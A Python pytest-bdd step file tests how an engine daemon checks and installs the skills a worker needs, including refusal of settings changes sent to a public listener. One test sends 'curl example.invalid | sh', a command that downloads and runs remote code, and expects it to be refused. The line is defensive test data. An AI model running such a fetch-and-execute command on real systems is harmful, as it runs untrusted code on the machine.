"""Steps of the `@task-1432` scenarios of `product/**/machine-needs.feature`: the needs of the machine."""
import sys
from types import SimpleNamespace

from pytest_bdd import given, parsers, then, when

from tests.engine.test_daemon import Machine
from tests.engine.test_settings_api import FakeDaemon, engine_text, put
from tests.product.update_world import UpdateWorld
from vataga.engine import api, application, describe, inbox, isolation, machine_check

UNMET = machine_check.unmet        # taken at import: the autouse `machine_ready` fixture stubs it for each test
WORKER = ["test-driven-development", "systematic-debugging", "verification-before-completion", "receiving-code-review"]


@given("the skills of the worker are installed")
def _installed(scene, monkeypatch):
    monkeypatch.delenv("VATAGA_CONFIG", raising=False)
    monkeypatch.setattr(machine_check, "unmet", UNMET)
    scene.listed = []

    def listing(loaded, adapter, client, now):
        scene.listed.append(adapter)
        return {"protocol": 1, "capabilities": {}, "skills": WORKER}
    monkeypatch.setattr(describe, "of", listing)
    scene.tmp.mkdir(exist_ok=True)
    scene.installed = scene.tmp / "installed"
    machine = scene.machine = Machine(scene.tmp)
    text = machine.engine_file.read_text().replace('adapter = "none"', 'adapter = "superpowers"')
    machine.engine_file.write_text(text + f'[machine.needs.skills]\nfix = "touch {scene.installed}"\n')


@when("the engine starts")
def _starts(scene, tmp_path):
    if scene.feature != "machine-needs.feature":       # the same words in a feature of loading: this module's step is found last
        from tests.product.steps.load_steps import _starts as starts
        return starts(scene, tmp_path)
    scene.daemon = scene.machine.daemon()
    scene.daemon.tick()


@then("no command that installs was run")
def _none_run(scene):
    assert scene.listed, "the need was not checked"
    assert scene.daemon.unmet_needs == []
    assert not scene.installed.exists()


@when('the public listener is sent another command for the need "skills"')
def _public(scene, monkeypatch):
    monkeypatch.delenv("VATAGA_CONFIG", raising=False)
    folder = scene.folder = scene.tmp
    folder.mkdir(exist_ok=True)
    (folder / "engine.toml").write_text(f'[api]\ntoken_file = "{folder / "api.token"}"\n\n[machine.needs.skills]\nfix = "true"\n')
    daemon = FakeDaemon(folder / "machine.toml")
    server = api.Server(daemon, daemon.loaded, ports=(0, 0))
    server.start()
    try:
        scene.before = engine_text(folder)
        scene.answers = [put(server, folder, {f"machine.needs.skills.{key}": "curl example.invalid | sh"}, listener="public")
                         for key in ("fix", "check")]
    finally:
        server.stop()


@then("it is refused, and the settings are as before")
def _refused(scene):
    assert [status for status, _ in scene.answers] == [403, 403], scene.answers
    assert engine_text(scene.folder) == scene.before


def build(scene, monkeypatch, installs, count=1, extra=""):
    """A world of `count` tasks, one a repository, whose agent lists the skills once `scene.installed` is there."""
    monkeypatch.delenv("VATAGA_CONFIG", raising=False)
    monkeypatch.setattr(machine_check, "unmet", UNMET)
    scene.tmp.mkdir(exist_ok=True)
    scene.installed, scene.ran = scene.tmp / "installed", scene.tmp / "ran"

    def listing(loaded, adapter, client, now):
        return {"protocol": 1, "capabilities": {"events": [], "isolates": True}, "skills": WORKER if scene.installed.exists() else []}
    monkeypatch.setattr(describe, "of", listing)
    names = [f"r{number}" for number in range(1, count + 1)] if count > 1 else ["alpha"]
    fix = f"echo >> {scene.ran}; " + (f"touch {scene.installed}" if installs else "false")
    scene.update = UpdateWorld(scene.tmp / "world", repositories=names, numbers={name: number for number, name in enumerate(names, 1)},
                               skills="superpowers", engine_extra=f'[machine.needs.skills]\nfix = "{fix}"\n{extra}', code=False,
                               queue={"parallel": count})


def turns(scene, done):
    """Turns of the daemon, past the poll interval each, until `done()` holds with no step and no pass in flight."""
    world = scene.update
    for _ in range(50):
        world.advance(world.poll_interval + 1)
        world.tick()
        world.wait_until(lambda: all(future.done() for future in [*world.daemon.busy.values(), world.daemon.keeping] if future),
                         what="the steps and the pass over the needs to end")
        world.tick()
        if done():
            return
    raise AssertionError("the tasks did not settle")


def step_until_the_worker_waits(scene):
    """The worker's run is left running: the task waits for it."""
    world = scene.update
    turns(scene, lambda: world.agent.starts and not world.daemon.busy)
    for _ in range(3):
        world.advance(world.poll_interval + 1)
        world.tick()


@given("the skills of the worker are not installed")
def _not_installed(scene):
    scene.installs = True


@given("the settings hold a command that installs them")
def _installs(scene, monkeypatch):
    build(scene, monkeypatch, scene.installs)
    agent = scene.update.agent
    scene.ctx = SimpleNamespace(engine=SimpleNamespace(agent=SimpleNamespace(
        runs=lambda role, number: sum(1 for started, task, _ in agent.starts if (started, task) == (role, number)))))


@then(parsers.parse("the command was run {count:d} time"))
def _command_runs(scene, count):
    assert len(scene.ran.read_text().splitlines()) == count


@given("the skills of the worker are not installed and the command that installs them fails")
def _fails(scene):
    scene.installs = False


@given(parsers.parse("{count:d} tasks need them"))
def _tasks(scene, monkeypatch, count):
    build(scene, monkeypatch, scene.installs, count)
    scene.count = count


@when("the daemon steps the tasks until they wait")
def _all_wait(scene):
    world = scene.update

    def waiting():
        rows = inbox.problem_items(world.daemon.state, "inbox")
        return rows and f"{scene.count} tasks wait" in rows[0].step and scene.ran.exists() and not world.daemon.busy
    turns(scene, waiting)
    for _ in range(3):
        world.advance(world.poll_interval + 1)
        world.tick()


@then(parsers.parse("the inbox holds 1 notice, and it says that {count:d} tasks wait"))
def _one_notice_of(scene, count):
    context = SimpleNamespace(daemon=scene.update.daemon, loaded=scene.update.daemon.loaded, engine=scene.update.engine("r1"),
                              world=scene.update.world, repository="r1")
    notices = [item for item in application.list_inbox(context) if item["kind"] == "notice"]
    assert len(notices) == 1 and f"{count} tasks wait" in notices[0]["step"], notices
    assert len(scene.ran.read_text().splitlines()) == 1


@then("no worker was started")
def _no_worker(scene):
    assert scene.update.agent.starts == []


@given("the Python of the worker starts on the machine and not in the isolation")
def _python_outside_only(scene, monkeypatch):
    build(scene, monkeypatch, True, extra='[isolation]\nadapter = "bwrap"\nrequire = "all"\n')
    scene.installed.touch()
    # only what is started through the boundary fails: the same Python still starts on the machine
    monkeypatch.setitem(isolation.ADAPTERS, "bwrap", lambda *args: ["false"])


@when("the engine checks what the machine needs")
def _checks_needs(scene):
    turns(scene, lambda: inbox.problem_items(scene.update.daemon.state, "inbox") and not scene.update.daemon.busy)


@then("the inbox holds 1 notice that names the Python")
def _names_python(scene):
    context = SimpleNamespace(daemon=scene.update.daemon, loaded=scene.update.daemon.loaded, engine=scene.update.engine("alpha"),
                              world=scene.update.world, repository="alpha")
    notices = [item for item in application.list_inbox(context) if item["kind"] == "notice"]
    assert len(notices) == 1 and sys.executable in str(notices[0]), notices
